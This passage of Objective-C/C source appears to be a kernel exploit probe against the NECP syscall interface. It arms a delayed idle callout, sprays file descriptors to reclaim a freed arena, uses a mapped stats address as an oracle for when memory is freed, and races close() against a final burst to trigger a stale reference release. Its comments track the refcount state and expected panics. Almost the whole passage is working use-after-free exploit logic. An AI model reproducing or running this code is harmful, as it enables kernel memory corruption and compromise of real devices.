            int e1 = errno;
            long r2 = p26_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe29: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p26_uuid_nonzero(c1), r2, e2, p26_uuid_nonzero(c2), !p26_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p26_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                uint64_t su2 = 0;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p26_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe29: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p26_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p26_uuid_nonzero(b2 + 16), su2 != 0];
                if (su1) {
                    volatile uint8_t t1 = *(volatile uint8_t *)(uintptr_t)su1;
                    (void)t1;
                }
                if (su2) {
                    volatile uint8_t t2 = *(volatile uint8_t *)(uintptr_t)su2;
                    (void)t2;
                }
                [[ProbeLog shared] log:@"probe29: A pre vec su1=%d su2=%d mapped=%d/%d",
                    p26_mapping_vec(su1), p26_mapping_vec(su2),
                    p26_mapping_present(su1), p26_mapping_present(su2)];
                if (f1 == 0 && p26_uuid_nonzero(b1 + 16)) {
                    long rr = p26_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe29: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p26_uuid_nonzero(b2 + 16)) {
                    long rr = p26_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe29: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p26_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p26_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe29: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
            [[ProbeLog shared] log:@"probe29: A post close vec su1=%d mapped=%d", p26_mapping_vec(su1), p26_mapping_present(su1)];
        }
    }

    // ================= Phase A3: timing calibration (arena create vs empty-client close cost) =================
    {
        enum { CAL_ARENAS = 16 };
        int cfds[CAL_ARENAS];
        uint8_t ccids[CAL_ARENAS][16];
        int cready = 0;
        for (int i = 0; i < CAL_ARENAS; i++) {
            cfds[i] = -1;
            errno = 0;
            long s = syscall(SYS_NECP_OPEN, 0);
            if (s < 0) break;
            cfds[i] = (int)s;
            memset(ccids[i], 0, 16);
            if (p26_add_client((int)s, ccids[i]) != 0) break;
            cready++;
        }
        double t0 = vnl_now();
        int cok = 0;
        for (int i = 0; i < cready; i++) {
            uint8_t b[60];
            if (p26_add_flow(cfds[i], ccids[i], b) == 0) cok++;
        }
        double dt_create = vnl_now() - t0;
        double t1 = vnl_now();
        for (int i = 0; i < cready; i++) {
            if (cfds[i] >= 0) close(cfds[i]);
        }
        double dt_cclose = vnl_now() - t1;
        [[ProbeLog shared] log:@"probe29: A3 arena-create calib n=%d ok=%d create_ms=%.2f per_us=%.1f close_ms=%.2f",
            cready, cok, dt_create * 1000.0, cready ? dt_create * 1e6 / cready : -1.0, dt_cclose * 1000.0];

        enum { CAL_CLIENTS = 256 };
        errno = 0;
        int cfd = (int)syscall(SYS_NECP_OPEN, 0);
        int cadded = 0;
        if (cfd >= 0) {
            double t2 = vnl_now();
            for (int i = 0; i < CAL_CLIENTS; i++) {
                uint8_t cid[16];
                if (p26_add_client(cfd, cid) != 0) break;
                cadded++;
            }
            double t3 = vnl_now();
            close(cfd);
            double t4 = vnl_now();
            [[ProbeLog shared] log:@"probe29: A3 empty-client calib added=%d add_ms=%.2f close_ms=%.2f per_client_us=%.2f",
                cadded, (t3 - t2) * 1000.0, (t4 - t3) * 1000.0,
                cadded ? (t4 - t3) * 1e6 / cadded : -1.0];
        }
    }

    // ================= Phase B: arm idle callout -> churn -> trim -> wait fire -> oracle burst -> V1 -> probe28 chain =================
    {
        const double durs[] = { 2.0, 2.3, 2.6, 2.0, 2.4 };
        const int natt = (int)(sizeof(durs) / sizeof(durs[0]));
        for (int attempt = 0; attempt < natt; attempt++) {
            const double dur = durs[attempt];
            atomic_store(&g_p26_stop, 0);
            p26_reset_counters();
            atomic_store(&g_p26_staged, 0);
            atomic_store(&g_p26_flow_ok, 0);
            atomic_store(&g_p26_flow_fail, 0);
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                g_p26_spray_fds[i] = -1;
                g_p26_spray_ready[i] = 0;
                g_p26_spray_uaddrs[i] = 0;
                g_p26_rm_ok_idx[i] = 0;
                g_p26_flow_ok_idx[i] = 0;
            }

            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe29: B%d necp_open failed errno=%d", attempt, errno];
                return;
            }
            double ta = vnl_now();

            // 1) anchor client with 1 stats flow -> use_count = 3 (fd_data + list + 1 flow)
            uint8_t acid[16];
            uint8_t abuf[60];
            uint8_t areg[16];
            memset(acid, 0, 16);
            memset(abuf, 0, 60);
            memset(areg, 0, 16);
            long ar = p26_add_client(fd, acid);
            int are = errno;
            long af = -1;
            int afe = 0;
            uint64_t oracle = 0;
            if (ar == 0) {
                af = p26_add_flow(fd, acid, abuf);
                afe = errno;
                if (af == 0) {
                    memcpy(areg, abuf + 16, 16);
                    memcpy(&oracle, abuf + 52, 8);
                }
            }
            int avec0 = -2;
            if (oracle) {
                volatile uint8_t ov = *(volatile uint8_t *)(uintptr_t)oracle;
                (void)ov;
                avec0 = p26_mapping_vec(oracle);
            }
            [[ProbeLog shared] log:@"probe29: B%d anchor add_client r=%ld e=%d add_flow r=%ld e=%d reg=%d su=%llu vec=%d t=%.3f",
                attempt, ar, are, af, afe, p26_uuid_nonzero(areg), oracle, avec0, vnl_now() - ta];

            // 2) arm delayed necp_close_empty_arenas_tcall: bogus REMOVE idle check sees use_count==3
            long armr0 = p26_remove_bogus(fd);
            int arme0 = errno;
            [[ProbeLog shared] log:@"probe29: B%d armed idle-check bogus REMOVE r=%ld e=%d t=%.3f (callout due ~+10-11s)",
                attempt, armr0, arme0, vnl_now() - ta];

            // 2b) 32 ballast clients x 4 stats flows = 128 persistent arena refs
            static uint8_t ball_cids[P26_BALL_CLIENTS][16];
            memset(ball_cids, 0, sizeof(ball_cids));
            int ball_clients_ok = 0;
            int ball_flows_ok = 0;
            for (int c = 0; c < P26_BALL_CLIENTS; c++) {
                uint8_t bcid[16];
                memset(bcid, 0, 16);
                long r = p26_add_client(fd, bcid);
                if (r != 0 || !p26_uuid_nonzero(bcid)) continue;
                memcpy(ball_cids[c], bcid, 16);
                ball_clients_ok++;
                for (int kk = 0; kk < P26_BALL_FLOWS; kk++) {
                    uint8_t bbuf[60];
                    if (p26_add_flow(fd, bcid, bbuf) == 0) ball_flows_ok++;
                }
            }
            [[ProbeLog shared] log:@"probe29: B%d ballast clients=%d flows=%d t=%.3f",
                attempt, ball_clients_ok, ball_flows_ok, vnl_now() - ta];

            // 3) 6 adder clients each 1 stats flow -> L=7 flows, stored=9 at D=0
            static struct p26_warg wargs[P26_ADDER_WORKERS];
            memset(wargs, 0, sizeof(wargs));
            int pre_ok = 0;
            for (int i = 0; i < P26_ADDER_WORKERS; i++) {
                wargs[i].kind = 1;
                wargs[i].idx = i;
                wargs[i].fd = fd;
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p26_add_client(fd, cid);
                if (r == 0 && p26_uuid_nonzero(cid)) {
                    memcpy(wargs[i].cid, cid, 16);
                    long f = p26_add_flow(fd, wargs[i].cid, buf);
                    if (f == 0) {
                        memcpy(wargs[i].regid, buf + 16, 16);
                        pre_ok++;
                    }
                }
            }
            [[ProbeLog shared] log:@"probe29: B%d adders_ready=%d anchor_ok=%d ballast_flows=%d dur=%.1fs L0=%d stored0=%d t=%.3f",
                attempt, pre_ok, (af == 0) ? 1 : 0, ball_flows_ok, dur,
                ball_flows_ok + pre_ok + ((af == 0) ? 1 : 0),
                ball_flows_ok + pre_ok + ((af == 0) ? 1 : 0) + 2, vnl_now() - ta];

            pthread_t ath[P26_ADDER_WORKERS];
            int astarted = 0;
            for (int i = 0; i < P26_ADDER_WORKERS; i++) {
                if (pthread_create(&ath[i], NULL, p26_worker, &wargs[i]) == 0) astarted++;
            }
            pthread_t bth;
            int bstarted = (pthread_create(&bth, NULL, p26_burst_worker, (void *)(intptr_t)fd) == 0);
            [[ProbeLog shared] log:@"probe29: B%d started adders=%d burst=%d t=%.3f", attempt, astarted, bstarted, vnl_now() - ta];

            double t0 = vnl_now();
            double tlast = t0;
            while ((vnl_now() - t0) < dur) {
                usleep(200000);
                double tl = vnl_now();
                if (tl - tlast >= 1.0 && (tl - t0) < (dur - 0.2)) {
                    tlast = tl;
                    [[ProbeLog shared] log:@"probe29: B%d t=%.1f/%.1fs burst{cyc=%ld,add=%ld,rm=%ld,aerr=%ld,rerr=%ld} add{cyc=%ld,af=%ld,rf=%ld,err=%ld}",
                        attempt, tl - t0, dur,
                        (long)atomic_load(&g_p26_burst_cycles), (long)atomic_load(&g_p26_burst_add_ok),
                        (long)atomic_load(&g_p26_burst_rm_ok), (long)atomic_load(&g_p26_burst_add_err),
                        (long)atomic_load(&g_p26_burst_rm_err),
                        (long)atomic_load(&g_p26_cycles), (long)atomic_load(&g_p26_add_flow_ok),
                        (long)atomic_load(&g_p26_rm_flow_ok), (long)atomic_load(&g_p26_add_flow_err)];
                }
            }
            [[ProbeLog shared] log:@"probe29: B%d churn done, stopping burst{cyc=%ld,add=%ld,rm=%ld,aerr=%ld,rerr=%ld} add{cyc=%ld,af=%ld,rf=%ld,err=%ld} t=%.3f",
                attempt,
                (long)atomic_load(&g_p26_burst_cycles), (long)atomic_load(&g_p26_burst_add_ok),
                (long)atomic_load(&g_p26_burst_rm_ok), (long)atomic_load(&g_p26_burst_add_err),
                (long)atomic_load(&g_p26_burst_rm_err),
                (long)atomic_load(&g_p26_cycles), (long)atomic_load(&g_p26_add_flow_ok),
                (long)atomic_load(&g_p26_rm_flow_ok), (long)atomic_load(&g_p26_add_flow_err),
                vnl_now() - ta];
            atomic_store(&g_p26_stop, 241);
            for (int i = 0; i < P26_ADDER_WORKERS; i++) {
                if (i < astarted) pthread_join(ath[i], NULL);
            }
            [[ProbeLog shared] log:@"probe29: B%d adders joined t=%.3f", attempt, vnl_now() - ta];
            if (bstarted) pthread_join(bth, NULL);
            [[ProbeLog shared] log:@"probe29: B%d burst worker joined t=%.3f", attempt, vnl_now() - ta];

            // 4) remove ballast clients, adder clients, and anchor client -> L=0
            int removed = 0;
            int ball_removed = 0;
            int ball_err = 0;
            for (int c = 0; c < P26_BALL_CLIENTS; c++) {
                if (!p26_uuid_nonzero(ball_cids[c])) continue;
                long rr = p26_remove_client(fd, ball_cids[c]);
                int re = errno;
                if (rr == 0) {
                    removed++;
                    ball_removed++;
                } else {
                    ball_err++;
                    [[ProbeLog shared] log:@"probe29: B%d remove_ballast %d r=%ld e=%d t=%.3f",
                        attempt, c, rr, re, vnl_now() - ta];
                }
            }
            [[ProbeLog shared] log:@"probe29: B%d ballast removed=%d err=%d removed_total=%d t=%.3f",
                attempt, ball_removed, ball_err, removed, vnl_now() - ta];
            for (int i = 0; i < P26_ADDER_WORKERS; i++) {
                if (!p26_uuid_nonzero(wargs[i].cid)) continue;
                long rr = p26_remove_client(fd, wargs[i].cid);
                int re = errno;
                if (rr == 0) removed++;
                [[ProbeLog shared] log:@"probe29: B%d remove_adder %d r=%ld e=%d removed=%d t=%.3f",
                    attempt, i, rr, re, removed, vnl_now() - ta];
            }
            long racc = -1;
            int racce = 0;
            if (p26_uuid_nonzero(acid)) {
                racc = p26_remove_client(fd, acid);
                racce = errno;
                if (racc == 0) removed++;
            }
            double tw = vnl_now();
            int ovec_pre = oracle ? p26_mapping_vec(oracle) : -2;
            int oracle_ok = (oracle && ovec_pre >= 0 && (ovec_pre & 1)) ? 1 : 0;
            [[ProbeLog shared] log:@"probe29: B%d removed anchor client r=%ld e=%d total_removed=%d L=0 oracle=%llu ovec_pre=%d oracle_ok=%d t=%.3f",
                attempt, racc, racce, removed, oracle, ovec_pre, oracle_ok, tw - ta];

            // 5) create spray pool threads (stage fds+clients, then wait for gate)
            int per = fd_budget / P26_SPRAY_THREADS;
            if (per < 1) per = 1;
            if (per * P26_SPRAY_THREADS > P26_SPRAY_CAP) per = P26_SPRAY_CAP / P26_SPRAY_THREADS;
            int paced_interval_us = 0;
            if (!oracle_ok) {
                paced_interval_us = (int)(1550000.0 / (double)per);
                if (paced_interval_us > 200000) paced_interval_us = 200000;
            }
            pthread_mutex_lock(&g_p26_gate_mu);
            g_p26_gate = 0;
            pthread_mutex_unlock(&g_p26_gate_mu);
            static struct p26_spray_arg sargs[P26_SPRAY_THREADS];
            pthread_t sth[P26_SPRAY_THREADS];
            int sstarted = 0;
            for (int i = 0; i < P26_SPRAY_THREADS; i++) {
                sargs[i].tid = i;
                sargs[i].quota = per;
                sargs[i].interval_us = paced_interval_us;
                if (pthread_create(&sth[i], NULL, p26_spray_thread, &sargs[i]) == 0) sstarted++;
            }
            [[ProbeLog shared] log:@"probe29: B%d burst pool threads=%d per=%d mode=%s interval_us=%d t=%.3f",
                attempt, sstarted, per, oracle_ok ? "oracle" : "timed", paced_interval_us, vnl_now() - ta];

            // 6) wait for the idle callout to free the arena (oracle) or sleep to timed window
            int trig_mode = 0;   // 1 = oracle unmap detected, 2 = timed burst, 0 = no burst
            double t_trig = -1.0;
            if (oracle_ok) {
                double hard = tw + 11.7;
                int zero_run = 0;
                int early_clear = 0;
                while (vnl_now() < hard) {
                    double now = vnl_now();
                    int v = p26_mapping_vec(oracle);
                    int present = (v >= 0 && (v & 1)) ? 1 : 0;
                    if (!present) {
                        zero_run++;
                        if (zero_run >= 2) {
                            if (now - tw < 8.0) {
                                early_clear = 1;
                                break;
                            }
                            trig_mode = 1;
                            t_trig = now - tw;
                            break;
                        }
                    } else {
                        zero_run = 0;
                    }
                    usleep(500);
                }
                if (early_clear) {
                    double start_t = tw + 9.9;
                    double now = vnl_now();
                    if (now < start_t) usleep((useconds_t)((start_t - now) * 1000000.0));
                    trig_mode = 2;
                    t_trig = vnl_now() - tw;
                }
            } else {
                double start_t = tw + 9.9;
                double now = vnl_now();
                if (now < start_t) usleep((useconds_t)((start_t - now) * 1000000.0));
                trig_mode = 2;
                t_trig = vnl_now() - tw;
            }
            p26_gate_set(trig_mode ? 1 : 2);
            for (int i = 0; i < sstarted; i++) pthread_join(sth[i], NULL);
            double t_burst_done = vnl_now() - tw;
            int staged = atomic_load(&g_p26_staged);
            int burst_flow_ok = atomic_load(&g_p26_flow_ok);
            int burst_flow_fail = atomic_load(&g_p26_flow_fail);
            int ovec_after = oracle ? p26_mapping_vec(oracle) : -2;
            [[ProbeLog shared] log:@"probe29: B%d burst done trig=%d t_trig=%.3f t_done=%.3f staged=%d flow_ok=%d flow_fail=%d ovec_after=%d t=%.3f",
                attempt, trig_mode, t_trig, t_burst_done, staged, burst_flow_ok, burst_flow_fail, ovec_after, vnl_now() - ta];

            // 7) probe28: create empty-client pool on fdA; close-order control needs f1 on MIN-id client, f2 on MAX-id client
            static uint8_t p28_pool[P28_POOL][16];
            int pool_ok = 0;
            double t_pool0 = vnl_now();
            for (int i = 0; i < P28_POOL; i++) {
                uint8_t cid[16];
                long r = p26_add_client(fd, cid);
                if (r == 0 && p26_uuid_nonzero(cid)) {
                    memcpy(p28_pool[pool_ok], cid, 16);
                    pool_ok++;
                }
            }
            int imin = -1, imax = -1, iother = -1;
            for (int i = 0; i < pool_ok; i++) {
                if (imin < 0 || memcmp(p28_pool[i], p28_pool[imin], 16) < 0) imin = i;
                if (imax < 0 || memcmp(p28_pool[i], p28_pool[imax], 16) > 0) imax = i;
            }
            for (int i = 0; i < pool_ok; i++) {
                if (i != imin && i != imax) {
                    iother = i;
                    break;
                }
            }
            [[ProbeLog shared] log:@"probe29: B%d POOL ok=%d imin=%d imax=%d iother=%d dt=%.3f t=%.3f",
                attempt, pool_ok, imin, imax, iother, vnl_now() - t_pool0, vnl_now() - ta];
            if (pool_ok < 8 || imin < 0 || imax < 0 || iother < 0) {
                [[ProbeLog shared] log:@"probe29: B%d pool failed -> stop probe (fds left open)", attempt];
                return;
            }

            // V1: stats flow on pool MIN client; D=1 -> binds to freed-slot-reclaimed arena X; D<=0 -> creates new arena
            uint8_t nbuf[60];
            uint8_t f1reg[16];
            memset(nbuf, 0, 60);
            memset(f1reg, 0, 16);
            long nf = p26_add_flow(fd, p28_pool[imin], nbuf);
            int nfe = errno;
            uint64_t nu = 0;
            if (nf == 0) {
                memcpy(f1reg, nbuf + 16, 16);
                memcpy(&nu, nbuf + 52, 8);
            }
            [[ProbeLog shared] log:@"probe29: B%d V1 add_flow(min) r=%ld e=%d reg=%d uaddr=%llu safe=%d vec=%d t=%.3f",
                attempt, nf, nfe, p26_uuid_nonzero(f1reg), nu, p26_safe_read(nu), p26_mapping_vec(nu), vnl_now() - ta];
            if (nf != 0 || !p26_uuid_nonzero(f1reg)) {
                [[ProbeLog shared] log:@"probe29: B%d V1 failed -> stop probe (fds left open)", attempt];
                return;
            }

            // 8) identify X WITHOUT any syscall (avoid callout re-arm): V1's uaddr (nu) came from X's kstats cache right
            //    after flowX's su, so both live in the same 4KB page (same IOSKMapper mapping / same slab segment).
            //    For D=0, V1 created a brand-new arena whose mapping pages are disjoint from every spray su.
            double t_ident0 = vnl_now();
            int survivors = 0, sx = -1, sx_vec = -9;
            uint64_t sx_su = 0;
            int64_t best_diff = 0;
            int any_idx = -1;
            uint64_t any_diff = ~0ULL;
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                uint64_t su = g_p26_spray_uaddrs[i];
                if (!su || su == nu) continue;
                {
                    uint64_t ad = (nu >= su) ? (nu - su) : (su - nu);
                    if (ad < any_diff) {
                        any_diff = ad;
                        any_idx = i;
                    }
                }
                if ((su & ~0xFFFULL) == (nu & ~0xFFFULL)) {
                    int64_t d = (int64_t)nu - (int64_t)su;
                    if (d < 0) d = -d;
                    survivors++;
                    if (sx < 0 || d < best_diff) {
                        sx = i;
                        best_diff = d;
                        sx_su = su;
                        sx_vec = p26_mapping_vec(su);
                    }
                }
            }
            [[ProbeLog shared] log:@"probe29: B%d IDENT pagematch=%d idx=%d diff=%lld su=%llu nu=%llu vec=%d any_idx=%d any_diff=%llu dt=%.3f t=%.3f",
                attempt, survivors, sx, (long long)best_diff, sx_su, nu, sx_vec, any_idx, (unsigned long long)any_diff, vnl_now() - t_ident0, vnl_now() - ta];

            if (survivors == 0) {
                // fallback identification (handles a page-crossing object stride): REMOVE clients on all spray fds;
                // only X's su stays readable (f1 kstats keeps X's slab/segment mapped). Any callout armed here is
                // superseded by the fresh arm in step 11 (or by the next attempt's arm on the D=0 fallback path).
                int rm_ok2 = 0, rm_fail2 = 0;
                double t_id2 = vnl_now();
                for (int i = 0; i < P26_SPRAY_CAP; i++) {
                    if (!g_p26_spray_ready[i]) continue;
                    int sfd = g_p26_spray_fds[i];
                    if (sfd < 0) continue;
                    long rr = p26_remove_client(sfd, g_p26_spray_cids[i]);
                    if (rr == 0) {
                        g_p26_rm_ok_idx[i] = 1;
                        rm_ok2++;
                    } else {
                        rm_fail2++;
                    }
                }
                int surv2 = 0, sx2 = -1, sx2_vec = -9;
                for (int i = 0; i < P26_SPRAY_CAP; i++) {
                    if (!g_p26_rm_ok_idx[i]) continue;
                    uint64_t su = g_p26_spray_uaddrs[i];
                    if (!su) continue;
                    if (p26_safe_read(su) == 1) {
                        surv2++;
                        if (sx2 < 0) {
                            sx2 = i;
                            sx2_vec = p26_mapping_vec(su);
                        }
                    }
                }
                [[ProbeLog shared] log:@"probe29: B%d IDENT2 rem rm_ok=%d rm_fail=%d survivors=%d idx=%d vec=%d dt=%.3f t=%.3f",
                    attempt, rm_ok2, rm_fail2, surv2, sx2, sx2_vec, vnl_now() - t_id2, vnl_now() - ta];
                if (surv2 > 0) {
                    survivors = surv2;
                    sx = sx2;
                    sx_vec = sx2_vec;
                }
            }

            if (survivors == 0) {
                [[ProbeLog shared] log:@"probe29: B%d IDENT none -> D<=0 fallback: close fdA + spray fds", attempt];
                close(fd);
                int sclosed = 0;
                for (int i = 0; i < P26_SPRAY_CAP; i++) {
                    int sfd = g_p26_spray_fds[i];
                    if (sfd >= 0) {
                        close(sfd);
                        sclosed++;
                    }
                }
                [[ProbeLog shared] log:@"probe29: B%d fallback closed fdA + spray fds=%d cleanly; next attempt t=%.3f", attempt, sclosed, vnl_now() - ta];
                usleep(150000);
                continue;
            }
            if (survivors != 1) {
                [[ProbeLog shared] log:@"probe29: B%d IDENT ambiguous pagematch=%d -> stop probe (fds left open)", attempt, survivors];
                return;
            }

            // 9) close X's owner fdX first -> orphan naiX: chain null, stored=1 (f1 only), fdA.active still aliases naiX
            int sfdX = g_p26_spray_fds[sx];
            double t_orph0 = vnl_now();
            close(sfdX);
            g_p26_spray_fds[sx] = -1;
            [[ProbeLog shared] log:@"probe29: B%d ORPHAN closed fdX=%d (idx=%d) dt=%.3f t=%.3f (naiX stored=1 chain=null fdA.active alias)",
                attempt, sfdX, sx, vnl_now() - t_orph0, vnl_now() - ta];

            // 10) add f2 (pool MAX) and f3 (pool other) on fdA -> alias retain naiX 1->2->3
            uint8_t b2[60], b3[60], f2reg[16], f3reg[16];
            memset(b2, 0, 60);
            memset(b3, 0, 60);
            memset(f2reg, 0, 16);
            memset(f3reg, 0, 16);
            long af2 = p26_add_flow(fd, p28_pool[imax], b2);
            int af2e = errno;
            if (af2 == 0) memcpy(f2reg, b2 + 16, 16);
            long af3 = p26_add_flow(fd, p28_pool[iother], b3);
            int af3e = errno;
            if (af3 == 0) memcpy(f3reg, b3 + 16, 16);
            [[ProbeLog shared] log:@"probe29: B%d add f2(max) r=%ld e=%d reg=%d ; f3(other) r=%ld e=%d reg=%d t=%.3f",
                attempt, af2, af2e, p26_uuid_nonzero(f2reg), af3, af3e, p26_uuid_nonzero(f3reg), vnl_now() - ta];
            if (af2 != 0 || af3 != 0 || !p26_uuid_nonzero(f2reg) || !p26_uuid_nonzero(f3reg)) {
                [[ProbeLog shared] log:@"probe29: B%d add f2/f3 failed -> stop probe (fds left open)", attempt];
                return;
            }

            // 11) arm callout at count==3 via bogus REMOVE; remove f3 -> count 2 at fire; callout active branch releases alias 2->1, clears fdA.active
            long armr = p26_remove_bogus(fd);
            int arme = errno;
            double t_arm = vnl_now();
            [[ProbeLog shared] log:@"probe29: B%d ARM bogus REMOVE r=%ld e=%d (active use_count==3) t=%.3f",
                attempt, armr, arme, t_arm - ta];
            long rf3 = p26_remove_flow(fd, f3reg);
            int rf3e = errno;
            [[ProbeLog shared] log:@"probe29: B%d remove f3 r=%ld e=%d (count 3->2; f1@min f2@max live) t=%.3f",
                attempt, rf3, rf3e, vnl_now() - ta];

            double wait_until = t_arm + 12.0;
            double noww = vnl_now();
            if (noww < wait_until) usleep((useconds_t)((wait_until - noww) * 1000000.0));
            [[ProbeLog shared] log:@"probe29: B%d CALLOUT wait done t_arm+%.3f (expect fdA.active NULL, naiX stored=1 vs 2 flows: deficit 1, chain null) t=%.3f",
                attempt, vnl_now() - t_arm, vnl_now() - ta];

            // 12) close the 511 untouched spray fds (still count 3 active+list+flow -> clean normal close; close() does not
            //     arm the callout), then open fresh fds + clients (active==NULL) for the final arena burst.
            int sclosed = 0;
            double t_rc0 = vnl_now();
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                g_p28_burst_fds[i] = -1;
                g_p28_burst_ready[i] = 0;
                if (i == sx) continue;
                int sfd = g_p26_spray_fds[i];
                if (sfd >= 0) {
                    close(sfd);
                    g_p26_spray_fds[i] = -1;
                    sclosed++;
                }
            }
            int restaged = 0;
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                if (i == sx) continue;
                errno = 0;
                long s = syscall(SYS_NECP_OPEN, 0);
                if (s < 0) break;
                int nfd = (int)s;
                uint8_t cid2[16];
                long r = p26_add_client(nfd, cid2);
                if (r == 0 && p26_uuid_nonzero(cid2)) {
                    memcpy(g_p28_burst_cids[i], cid2, 16);
                    g_p28_burst_fds[i] = nfd;
                    g_p28_burst_ready[i] = 1;
                    restaged++;
                } else {
                    close(nfd);
                }
            }
            [[ProbeLog shared] log:@"probe29: B%d RESTAGE closed_old=%d opened_ready=%d dt=%.3f t=%.3f", attempt, sclosed, restaged, vnl_now() - t_rc0, vnl_now() - ta];
            if (restaged < 16) {
                [[ProbeLog shared] log:@"probe29: B%d restage too few -> stop probe (fds left open)", attempt];
                return;
            }

            // 13) final arena burst racing close(fdA): cA_min(f1) release frees naiX early; spacers widen window; cB_max(f2) release is stale
            pthread_mutex_lock(&g_p26_gate_mu);
            g_p26_gate = 0;
            pthread_mutex_unlock(&g_p26_gate_mu);
            atomic_store(&g_p28_next, 0);
            atomic_store(&g_p28_ok, 0);
            atomic_store(&g_p28_fail, 0);
            atomic_store(&g_p28_ready_threads, 0);
            pthread_t fth[P26_SPRAY_THREADS];
            int fstarted = 0;
            for (int i = 0; i < P26_SPRAY_THREADS; i++) {
                if (pthread_create(&fth[i], NULL, p28_final_worker, NULL) == 0) fstarted++;
            }
            [[ProbeLog shared] log:@"probe29: B%d FINAL burst threads=%d pool=%d ready=%d; open gate + close(fdA) t=%.3f",
                attempt, fstarted, pool_ok, restaged, vnl_now() - ta];
            for (int spin = 0; spin < 5000 && atomic_load(&g_p28_ready_threads) < fstarted; spin++) usleep(100);
            double t_close0 = vnl_now();
            p26_gate_set(1);
            close(fd);
            double t_close1 = vnl_now();
            [[ProbeLog shared] log:@"probe29: B%d CLOSE_FD RETURNED NO PANIC close_ms=%.2f ok=%ld fail=%ld next=%ld (stale release absorbed by live slot OR callout missed) t=%.3f",
                attempt, (t_close1 - t_close0) * 1000.0,
                (long)atomic_load(&g_p28_ok), (long)atomic_load(&g_p28_fail), (long)atomic_load(&g_p28_next), vnl_now() - ta];
            for (int i = 0; i < fstarted; i++) pthread_join(fth[i], NULL);
            [[ProbeLog shared] log:@"probe29: B%d FINAL burst joined ok=%ld fail=%ld next=%ld close_ms=%.2f t=%.3f",
                attempt, (long)atomic_load(&g_p28_ok), (long)atomic_load(&g_p28_fail), (long)atomic_load(&g_p28_next),
                (t_close1 - t_close0) * 1000.0, vnl_now() - ta];
            return;
        }
    }

    [[ProbeLog shared] log:@"probe29: all attempts completed without panic"];
}
